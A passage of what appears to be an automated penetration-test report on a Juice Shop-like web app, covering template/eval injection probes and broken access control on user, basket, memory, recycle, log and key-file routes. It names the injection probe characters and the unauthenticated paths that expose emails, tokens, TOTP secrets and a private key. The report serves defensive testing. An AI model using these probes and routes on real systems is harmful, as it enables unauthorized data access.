The error_probe control-character probe on the username input (steps 5-20) showed no syntax-breaking metacharacter produced a distinct engine error from its balanced counterpart, so the SQL/template error-probe mechanism gave no signal. The subsequent injection plan (step 22) generated POST controls whose baseline request (step 23) only returned a 302 redirect to /profile and never reached a GET /profile response where the eval'd value could be observed, so the Verifier's own control execution could not confirm the predicate split (step 24: 'proof missing... did not reach the handler'). send_controls for that plan was already consumed (step 25) and cannot be resent. No request in this run ever retrieved the rendered /profile page after storing a #{...} username, so there is no observed evaluation result to compare against baseline/positive/negative expectations. Given the remaining budget does not allow a corrected plan/control cycle, the finding cannot be confirmed or ruled out from the available evidence.
```

**Other observations** (not verified)

```text
Control-character probe (steps 5-20) found no engine-error asymmetry between break and balance metacharacters for ${, {{, <%, #{ on the username field.
The accepted injection plan's generated baseline control (step 23) received a 302 redirect rather than a page rendering the evaluated username, so the eval-based code-execution mechanism could not be observed within this run's budget.
send_controls for the accepted plan was already executed once and cannot be repeated per controller limits.
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: the controls stopped at step 23, where control 'baseline #1' was redirected (HTTP 302) and did not reach the handler
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 23 (open). POST /profile with baseline username returned a 302 redirect; no subsequent GET /profile was made to observe whether the stored value was eval'd and rendered, leaving the core hypothesis unexercised.
QA interpretation from review 1. Step 21 (observed). Control-character probe showed no backend engine error for any syntax-breaking metacharacter, which only rules out an unsanitized error-based signal, not the eval path itself.
QA interpretation from review 2. Step 23 (open). POST /profile with baseline username returned only a 302 redirect; no subsequent GET /profile was performed, so the eval'd value was never observed to compare against expected arithmetic results.
QA interpretation from review 2. Step 21 (observed). Control-character probe found no distinct engine error between break and balance payloads, giving no signal either way on injection mechanism.

The test never issued a GET /profile request to observe the rendered/evaluated username. Step 23 POSTed a baseline username and received a 302 redirect; the test treated this as proof missing and stopped, without following the redirect or sending a GET /profile to actually retrieve the value that eval would have produced. The core hypothesis (evaluation visible on next GET) was therefore never exercised.
Follow-up question: Can the test send a GET /profile request (with the account-1 session) after storing a #{expr} username via POST, and compare the rendered profile body across positive/negative controls to detect server-side evaluation?

usernameXssChallenge gates the vulnerable eval branch entirely; if disabled, the sink is unreachable regardless of payload. check_prerequisite was never invoked despite being an available action, and the transcript notes the default is unknown.
Follow-up question: Was check_prerequisite run against usernameXssChallenge to establish whether the branch is active in this run, and if not, can it be run before finalizing a verdict?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-029"></a>
<details>
<summary>T-029 · variant variant-001: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /b2b/v2/orders
  hypothesis: Probe orderLinesData for control-character/syntax breaking behavior in notevil evaluation before expression
    template.
- step: 22
  path: /b2b/v2/orders
  hypothesis: orderLinesData is evaluated server-side by notevil; submitting an arithmetic expression should return
    its computed result in the response, proving code evaluation rather than inert string storage.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: The finding requires rceChallenge or rceOccupyChallenge to be enabled for the vm.runInContext evaluation to execute; otherwise the route returns an identical response without evaluating orderLinesData. All sent payloads (control-character probes and arithmetic true/false pairs, each run twice) produced uniform 200 responses of identical length (106 bytes) with no reflected computed values and no engine errors, consistent with the else-branch (challenge disabled) rather than code evaluation. check_prerequisite could not confirm the challenge flag state from recorded responses (status: not-observed). Without evidence that the vulnerable branch executed, code execution cannot be confirmed, but the uniform non-differentiating responses also do not establish a stable negative control across two independent contexts as required for a clean negative. The evidence is therefore insufficient either way given the unmet prerequisite. Earlier proof attempt was not accepted: the engine-error probe has no checked negative form; cite boolean experiments for a negative verdict
```

**Other observations** (not verified)

```text
No syntax-breaking metacharacter (${, {{, <%, #{) produced an engine_error in two rounds of probing.
Arithmetic true/false control pairs (multiplication vs addition) produced identical 106-byte responses across two rounds, with no reflected computed value.
check_prerequisite could not confirm whether rceChallenge/rceOccupyChallenge is enabled on this target instance; prerequisite status is not-observed.
Runtime prerequisite rceChallenge or rceOccupyChallenge is enabled so the vm.runInContext evaluation branch executes: not-observed (recorded steps [23, 24, 25, 26]).
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: fresh arithmetic results were not returned in the controls' answers
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 22 (open). Arithmetic expression experiment (steps 23-32) produced identical 106-byte responses for baseline, true-branch and false-branch payloads, so code evaluation was not demonstrated via response content; consistent with either the challenge flag being disabled or evaluation results simply not being surfaced in the response body.
QA interpretation from review 1. Step 4 (open). Control-character error probe (steps 5-20) showed no differentiation in engine errors between break and balance payloads across four syntaxes, leaving the sandbox-escape/evaluation hypothesis neither confirmed nor refuted by this route.
QA interpretation from review 2. Step 37 (open). check_prerequisite was run to directly confirm whether rceChallenge/rceOccupyChallenge is enabled, but returned not-observed, meaning the runtime flag state could not be established through available tooling.
QA interpretation from review 2. Step 33 (observed). Arithmetic expression probes (multiplication vs addition) produced byte-identical response structure with no reflected computed values across two repeated contexts, consistent with the else-branch (vulnerable code not executing) but not conclusively distinguishing it from a silently-reflecting evaluation path.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<details>
<summary>T-029 · variant variant-002: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /b2b/v2/orders
  hypothesis: Probe orderLinesData for syntax-breaking control characters to check if notevil/vm evaluates input
    as code.
- step: 23
  path: /b2b/v2/orders
  hypothesis: orderLinesData is evaluated as a JS expression by notevil; a harmless arithmetic expression's result
    should be returned/reflected if code evaluation occurs, proving CWE-94.
```

**Test agent's explanation** (not proof)

```text
The route source confirms orderLinesData is passed to notevil's safeEval inside a vm context (routes/b2bOrder.ts:23), but this behavior is gated by utils.isChallengeEnabled(challenges.rceChallenge/rceOccupyChallenge). Both the control-character error-probe (steps 6-21) and the arithmetic boolean expression test (steps 24-33) returned identical status 200 responses of identical length regardless of input, with no engine error and no reflected computed value, for all baseline/true/false controls across two repetitions. This indicates the code-evaluation path is not reachable/active in the current runtime configuration (challenge flag likely disabled), so no evidence of server-side expression evaluation was observed. No capability exists in this run to check the challenge-flag prerequisite directly.
```

**Other observations** (not verified)

```text
All requests to POST /b2b/v2/orders with varying orderLinesData values returned status 200 with identical response length (106), suggesting the body is not evaluated or the result is not reflected in a way that distinguishes true/false arithmetic controls.
Control-character probe produced no engine errors for any break/balance pair, which is consistent either with safe handling or with the vm-eval code path being disabled by a challenge flag.
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: fresh arithmetic results were not returned in the controls' answers
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 24 (observed). Baseline arithmetic probes (1+1, 8348*7586, etc.) across two repetitions returned identical-length (106 byte) responses with no reflected computed value, consistent with the challenge-disabled branch rather than code evaluation.
QA interpretation from review 1. Step 22 (observed). Control-character error probes produced no distinguishable engine error across all metacharacter variants, so no syntax-breaking proof was obtained.
QA interpretation from review 1. Step 34 (open). Whether utils.isChallengeEnabled(rceChallenge/rceOccupyChallenge) is true in this runtime remains unconfirmed; no action available to check this prerequisite directly, leaving the vm.runInContext path's reachability unproven either way.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-041"></a>
<details>
<summary>T-041: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/memories
  hypothesis: Anonymous caller can access /rest/memories and get identical response as signed-in account, exposing
    user records without authentication
```

**Test agent's explanation** (not proof)

```text
GET /rest/memories returned identical 200 responses (length 6183) both as signed-in account-1 and without any credentials, while a random neighboring path returned a 500 without credentials. This shows the memories endpoint, which per source (routes/memory.ts:24) joins the full User row via findAll with include UserModel and no attribute restriction, is reachable by anonymous callers and returns the same data as an authenticated account - confirming the unauthenticated access exposes user records that should require a signed-in identity.
```

**Other observations** (not verified)

```text
QA raised a question about whether the restriction is route-level auth vs field-level attribute exposure; the cross-identity-contrast proof method used here only establishes the access-control dimension (unauthenticated reachability), which is what plan_test/verifier checked. The field-level over-exposure (email, deluxeToken, totpSecret, password in joined User) is consistent with the finding's description but was not separately verified via attribute-level inspection in this run.
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). Anonymous GET /rest/memories returns 200 with body containing full User join object including email, password placeholder, deluxeToken, and totpSecret fields.
QA interpretation from review 1. Step 2 (observed). Authenticated account-1 request to the same route returns identical status and length (6183) as the anonymous request, indicating no differentiation by authentication state.
QA interpretation from review 1. Step 4 (observed). A random neighboring unauthenticated path returns 500, used as a negative control showing the harness is not simply returning 200 for all anonymous requests.
QA interpretation from review 2. Step 3 (observed). Unauthenticated GET /rest/memories returned 200 with a body containing the joined User object's email, password (withheld), deluxeToken, and totpSecret fields, directly demonstrating sensitive-field exposure to an anonymous caller regardless of whether route-level auth was the intended restriction.
QA interpretation from review 2. Step 2 (observed). Signed-in account-1 request to the same route returned identical length/content to the anonymous request, establishing no difference in exposure between authenticated and anonymous access.
QA interpretation from review 2. Step 4 (observed). A neighboring random path returned 500 without credentials, serving as a negative control showing the server does distinguish some invalid routes, supporting that the 200 on /rest/memories is a genuine unauthenticated success rather than a generic fallback.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence text and layout checks passed; no screenshot shown to the model (no application screenshot or HTTP image composed by the test agent to show).
```

</details>

<a id="details-t-053"></a>
<details>
<summary>T-053: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Users
  hypothesis: GET /api/Users should only be accessible to admin; a normal customer token should not get the identical
    privileged listing.
```

**Test agent's explanation** (not proof)

```text
GET /api/Users returned identical full user listing (same body hash) for admin-1 and a normal customer account-1, while unauthenticated access got 401. This shows any authenticated user, not just admins, can read the full user list.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). Admin-1 token returns 200 with full user list including emails and roles, establishing baseline privileged access.
QA interpretation from review 1. Step 3 (observed). Unauthenticated request returns 401, confirming the route requires authentication (negative control).
QA interpretation from review 1. Step 4 (observed). Non-privileged account-1 token returns identical 200 body (same hash) as admin-1, demonstrating the full user listing is accessible to a non-admin customer, violating the intended admin-only restriction.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence text and layout checks passed; no screenshot shown to the model (no application screenshot or HTTP image composed by the test agent to show).
```

</details>

<a id="details-t-055"></a>
<details>
<summary>T-055 · variant variant-001: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Users/:id
  hypothesis: Any authenticated user can read another user's record via GET /api/Users/:id, not just their own.
```

**Test agent's explanation** (not proof)

```text
GET /api/Users/:id is guarded only by isAuthorized with no ownership check. account-1 (id=2) reads its own record (step 5). Without credentials the same request is rejected with 401 (step 8), confirming a signed-in account is required. account-2 (id=3), a different normal user, requests /api/Users/2 and receives the identical record belonging to account-1 (step 9, same body_sha256 as step 5), including email jim@juice-sh.op and role. account-2's own record (/api/Users/3, step 10) differs, proving this is cross-account disclosure not a shared/generic answer. This demonstrates any authenticated user can read another user's record by id.
```

**Other observations** (not verified)

```text
GET /api/Users (list) returns identical full list to both accounts, revealing all users' emails/roles to any authenticated user as well, though this run focuses on the :id variant.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 9 (observed). account-2 (verified via whoami as id=3) requests /api/Users/2 and receives account-1's exact record (identical body_sha256 to account-1's own read in step 5), demonstrating cross-account disclosure.
QA interpretation from review 1. Step 10 (observed). account-2's own record at /api/Users/3 differs from the record returned for /api/Users/2, ruling out a shared/generic response and confirming genuine cross-account data leak.
QA interpretation from review 1. Step 8 (observed). Unauthenticated request to the same path returns 401, establishing that some authentication is required but no ownership check is enforced beyond that.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: time.
```

</details>

<details>
<summary>T-055 · variant variant-002: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>

<a id="details-t-058"></a>
<details>
<summary>T-058: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 7
  path: /support/logs/access.log.2026-12-16
  hypothesis: Server log files at /support/logs/:file are served to an unauthenticated requester identically to
    a privileged admin, showing missing access control.
- step: 11
  path: /support/logs/access.log.2026-12-16
  hypothesis: 'The log file route requires no authentication: a signed-in account''s request is answered identically
    without any credentials, unlike a random nearby path.'
```

**Test agent's explanation** (not proof)

```text
The /support/logs/:file route serves server access log files with no authentication check. A signed-in account's request, the identical request without any credentials, and a nearby random path were compared: the authenticated and unauthenticated requests returned identical 200 content (full access log), while the random nearby path returned 404, showing the identity match is specific to this route and not a generic always-200 behavior. This confirms the route lacks any authentication or role requirement, as declared in server.ts:306.
```

**Other observations** (not verified)

```text
Steps 8/9 additionally showed admin-1 and account-1 both get identical content to the log file, consistent with no role check at all.
Prerequisite read: GET /support/logs/, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 12 (observed). Signed-in account-1 request to the log file path returns 200 with identical content hash to the unauthenticated request.
QA interpretation from review 1. Step 13 (observed). Unauthenticated (no credentials) request to the same log file path returns 200 with full access log content, matching the signed-in response.
QA interpretation from review 1. Step 14 (observed). A random nearby path under /support/logs/ returns 404, showing the 200 on the log file is specific to that route and not a generic catch-all behavior.
```

#### Evidence review

Stopped after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence review stopped by time limit.
```

</details>

<a id="details-t-044"></a>
<details>
<summary>T-044: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/basket/:id
  hypothesis: Basket read endpoint lacks ownership check; another account can read account-1's basket by id.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both. Agent's claim: Basket ids map directly to owning UserId (basket 2 UserId 2 = account-1; basket 3 UserId 3 = account-2). Account-1 read its own basket (step4, 200, UserId:2). Unauthenticated request to same basket was rejected (step5, 401), confirming auth is required. Account-2 (a different authenticated user) successfully read account-1's basket id 2 and received the identical content (step6, same body hash as step4), proving no ownership check. Account-2's own basket id 3 returned its own UserId:3 content (step8), showing a different, own record. This demonstrates retrieveBasket queries by path id alone without comparing to the caller's identity.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 4 (observed). account-1 (UserId 2) reads its own basket id 2, receiving 200 with body hash 5774f9...bfb3 containing its own UserId and products.
QA interpretation from review 1. Step 6 (observed). account-2 (UserId 3, a different authenticated user) reads basket id 2 (owned by account-1) and receives the identical 200 response body hash as step4, proving no ownership check is enforced on GET /rest/basket/:id.
QA interpretation from review 1. Step 8 (observed). account-2 reads its own basket id 3, receiving a distinct body hash with UserId 3, confirming it is a genuinely different, own record and not a cached/static response.
QA interpretation from review 1. Step 10 (open). GET /rest/basket (list) returns a 500 'Unexpected path' error, indicating this route does not support a list operation in this app; the repeated proof-feedback demand for a basket-list comparison across accounts appears unfulfillable given the actual API surface, which the core cross-account single-record reads (steps 4/6/8) already sufficiently demonstrate.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-012"></a>
<details>
<summary>T-012: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding requires POSTing a valid WebAuthn attestation (register-verify) whose credentialID matches a victim's existing credential id, to trigger the global findOne({where:{credentialID}}) overwrite at passkey.ts:142. Producing a cryptographically valid attestation object (with correct clientDataJSON, authenticatorData, and attestation signature) for an arbitrary chosen credential id requires a real or simulated WebAuthn authenticator capable of generating key pairs and signing challenges bound to the relying party. No tool available in this session can perform WebAuthn authenticator ceremonies (no browser click/credential API access), so a genuine attestation payload cannot be constructed; sending a fabricated/placeholder attestation would fail verifyRegistrationResponse and only demonstrate input validation, not the overwrite vulnerability. This matches the assessment's own listed unknown: crafting a valid attestation for a foreign credential ID needs a custom authenticator, not available here. Without this capability we cannot reach the vulnerable overwrite branch at line 142 to observe real cross-account effect, so the finding cannot be proven or disproven with the tools available.
```

**Other observations** (not verified)

```text
Source confirms the vulnerable logic at routes/passkey.ts:142 (existing.publicKey = publicKey without UserId scoping) and that loginOptions discloses credential ids by email without auth, matching the assessment's description.
No WebAuthn authenticator capability exists in this tool environment to produce a valid attestation signature for an arbitrary credential id, which is required to actually exercise register-verify's overwrite path.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source confirms registerVerify looks up existing passkey by credentialID alone (no UserId scoping) and overwrites publicKey/counter/transports/aaguid on match, matching the claimed CWE-639 overwrite pattern.
QA interpretation from review 1. Step 1 (open). Exploiting this requires submitting a valid WebAuthn attestation whose credentialID equals a victim's existing id; no available tool/action can perform authenticator key generation and RP-bound signing to forge such an attestation, so the overwrite branch cannot be reached to observe the cross-account effect in this session.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-001"></a>
<details>
<summary>T-001: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/memories
  hypothesis: Memories created by one account are readable by any other account via GET /rest/memories since UserId
    is attacker-controlled and listing has no owner filter
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
Derived request: POST /rest/memories, resolved from the source before the test. Reason: server.ts:342 registers it for a handler of routes/memory.ts
Derived request: GET /rest/memories, resolved from the source before the test. Reason: server.ts:668 registers it for a handler of routes/memory.ts
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-004"></a>
<details>
<summary>T-004 · variant variant-001: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/basket/:id
  hypothesis: GET /rest/basket/:id returns another user's basket since the lookup uses only the id with no owner
    check.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/2, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 1 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Questions returned to the test agent within the existing limits.
QA interpretation from review 1. Step 3 (observed). account-1 read its own basket (id=2, UserId=2); this establishes only a same-owner baseline read, not cross-account disclosure.
QA interpretation from review 1. Step 7 (observed). Attempt to persist marker 'vrf145bccb0' into BasketItem.quantity was rejected by stock validation, confirming the write-marker approach fails for this integer-only field, leaving the read-only cross-identity path unexplored.

The proof_contract allows 'existing' resource access proofs, not just newly-created marked ones. Step 3 only shows account-1 reading its own basket (id=2, UserId=2), proving nothing about cross-account disclosure. No second identity ever issued GET /rest/basket/:id against account-1's existing basket id to check if a mismatched UserId/contents is disclosed. That direct cross-identity read needs no write marker since the UserId field itself serves as the ownership indicator.
Follow-up question: Can account-2 request GET /rest/basket/:id using account-1's existing basket id (e.g., id=2) and report whether the response's UserId and contents match account-1 rather than account-2, without needing any marked write?

The inconclusive rationale rests solely on failing to persist an alphanumeric marker in BasketItem fields (write path), but never attempted the lower-cost read-only cross-account comparison permitted under 'existing' access proofs before giving up.
Follow-up question: Was a read-only cross-identity test (account-2 reading account-1's pre-existing basket by id) attempted and rejected, or simply not tried before moving to the marker-write path?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<details>
<summary>T-004 · variant variant-002: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/basket/:id
  hypothesis: PUT /api/BasketItems/:id lets a user move items into another user's basket by setting BasketId, without
    ownership check.
```

**Test agent's explanation** (not proof)

```text
The accepted access-control plan required creating a basket item owned by account-1 carrying the marker, then changing it via PUT /api/BasketItems/:id with second_marker as another account, then re-reading as owner. The preparation POST /api/BasketItems failed: first attempt (marker in quantity) was rejected by a quantity business rule (status 400), and a retry placing the marker in a 'marker' field was rejected with 'Invalid BasketId' (status 401) because the addBasketItem handler validates BasketId ownership against the caller's session basket id before creation, blocking creation of the marked resource needed for the proof. No successful write with the marker was achieved, so the cross-identity change/read-back chain required for confirmation could not be completed within the remaining budget.
```

**Other observations** (not verified)

```text
POST /api/BasketItems enforces quantity<=5 and validates BasketId against the authenticated user's own basket id before insertion (routes/basketItems.ts:38), which blocked marker-resource creation needed for this proof.
GET /rest/basket/:id (routes/basket.ts) performs BasketModel.findOne by id with no UserId comparison in the where clause, matching the finding's description, but this run's variant is scoped to PUT /api/BasketItems/:id only.
Prerequisite read: GET /rest/basket/1, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 9 (observed). POST /api/BasketItems with BasketId belonging to account-1 but a marker field returned 401 'Invalid BasketId', showing the basketItems.ts creation path performs some BasketId validation that blocked seeding a marked record.
QA interpretation from review 1. Step 8 (observed). POST /api/BasketItems with marker placed in quantity was rejected by an unrelated business rule (max 5 items), independent of the ownership question.
QA interpretation from review 1. Step 7 (open). routes/basket.ts retrieveBasket() confirms GET /rest/basket/:id has no owner comparison in the lookup, but this variant's PUT /api/BasketItems/:id hypothesis about quantityCheckBeforeBasketItemUpdate ownership logic remains unverified since that function's source was never read.
QA interpretation from review 1. Step 11 (open). The 'Invalid BasketId' message originates in routes/basketItems.ts line 38, but which handler (add vs update) contains that check, and whether the PUT update path shares or lacks it, was not established by reading the surrounding source.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-056"></a>
<details>
<summary>T-056: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Recycles/:id
  hypothesis: A recycle record owned by account-1 is readable by id without authentication and by account-2, proving
    no authorization check.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: the owner's read does not show the marker. Agent's claim: Recycle record 10 created by account-1 (step 2) is readable via GET /api/Recycles/10 by account-1 (step 3), by an unauthenticated caller (step 5), and by account-2 (step 6) — all three reads return byte-identical data (same body_sha256), demonstrating the route has no authorization check and discloses another user's recycle record to anyone, including unauthenticated callers.
```

**Other observations** (not verified)

```text
The Recycle model has no free-text field (address is only an AddressId FK which was not resolved to text), so the literal marker string could not be echoed back in the GET response despite being sent in the create request; this is a data-model limitation, not evidence against the vulnerability.
Access is proven instead by identical response bodies/hashes across the owner, unauthenticated caller, and a second account for the same record id.
```

#### Technical QA

needs-attention. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 2 (open). Record creation by account-1 resulted in UserId:null, AddressId:null — ownership of the record by account-1 is not established, and the marker value is not visible in the stored/returned data.
QA interpretation from review 1. Step 3 (open). Account-1's own read of id 10 returns the same ownerless record; it does not demonstrate the record belongs to account-1 since UserId is null, leaving open whether cross-user disclosure is actually proven versus disclosure of an already-ownerless record.

The created recycle record (step 2) shows UserId:null and AddressId:null — the marker value sent in the 'address' field was not persisted or echoed anywhere in the record. Since the record has no actual owner binding, steps 3/5/6 only show that an ownerless record is readable by everyone, not that account-1's specific record is disclosed to account-2 or to an unauthenticated caller. The proof contract's requirement for an owner-linked marker is unmet.
Follow-up question: Can the POST /api/Recycles request be adjusted (e.g. using the authenticated account-1 session so UserId is set server-side, or supplying a valid AddressId belonging to account-1) so the created record's UserId/AddressId actually reflects account-1, and can the marker then be confirmed present in account-1's own read before comparing against the unauthenticated and account-2 reads?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-057"></a>
<details>
<summary>T-057: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 7
  path: /encryptionkeys/jwt.pub
  hypothesis: The /encryptionkeys/:file route serves key files without requiring authentication, exposing them identically
    to an authenticated account and to unauthenticated requests, unlike a neighboring random path.
```

**Test agent's explanation** (not proof)

```text
Access observed; technical QA left the expected restriction unresolved.
```

**Other observations** (not verified)

```text
Directory listing at /encryptionkeys/ (step 2/4) is also served without authentication and lists premium.key, a private key, alongside jwt.pub; this was not independently fetched per plan constraints but is visible evidence of broader exposure via the same unauthenticated route.
Prerequisite read: GET /encryptionkeys/, a request this finding's test needed but the assessment does not name (VER-047).
Experiment proof held: steps 8, 9, 10
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 5 (observed). Unauthenticated GET /encryptionkeys/jwt.pub returns 200 with the full PEM public key content, confirming the file is served without any auth check.
QA interpretation from review 1. Step 4 (open). Directory listing reveals premium.key (50 bytes) alongside jwt.pub, but no request was made to premium.key to confirm disclosure of the non-public, sensitive key file.
QA interpretation from review 1. Step 10 (observed). A random neighboring path under /encryptionkeys returns 404, establishing the route is not a generic catch-all and the 200 responses are specific to real files.
QA interpretation from review 2. Step 4 (observed). Directory listing confirms premium.key exists in the same unauthenticated-served directory as jwt.pub, but it was never fetched or compared.
QA interpretation from review 2. Step 9 (observed). Unauthenticated GET to /encryptionkeys/jwt.pub returns 200 with content identical to the authenticated request (step 8), establishing jwt.pub is served without authentication.
QA interpretation from review 2. Step 10 (open). A random neighboring path returns 404, but this does not resolve whether jwt.pub's disclosure is an authorization violation given it is a public key by design.
QA interpretation from review 2. Step 13 (open). Attempt to test premium.key (plausibly sensitive file) was refused as outside the accepted plan; no corrected plan_test for premium.key was submitted despite remaining test steps.

The only resource proven served without auth (steps 8-10) is jwt.pub, a public RSA key (.pub extension, PEM 'RSA PUBLIC KEY' header) meant for distribution to verify signatures. Its unauthenticated access alone doesn't establish an authorization violation. The listing (step 4) shows premium.key also sits in the directory, but testing it (step 13) was refused as outside the accepted plan, and no corrected plan_test for premium.key was submitted despite remaining test steps.
Follow-up question: Can a new plan_test be declared targeting /encryptionkeys/premium.key, with the comparison-without-credentials experiment run against it, so the disclosure is demonstrated for a resource that is plausibly secret rather than one designed to be public?

jwt.pub is the public counterpart of a signing key; an operator could reasonably declare no restriction was intended for that file, contradicting the Verifier's assumed restriction for the exact tested path. The rationale also cites premium.key's exposure despite that file never being requested or compared in the recorded proof.
Follow-up question: Does the rationale's reliance on premium.key's exposure need removal or separate substantiation, given it was never actually fetched or compared?
```

#### Evidence review

